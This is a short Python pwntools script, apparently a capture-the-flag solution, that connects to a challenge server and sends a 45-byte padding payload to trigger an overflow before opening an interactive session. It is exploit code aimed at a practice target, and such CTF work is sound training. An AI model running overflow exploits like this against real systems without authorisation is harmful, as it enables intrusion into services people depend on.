from pwn import *

p = remote("node5.anna.nssctf.cn", "26462")

payload = flat(b'a' * 45)

p.sendline(payload)
p.interactive()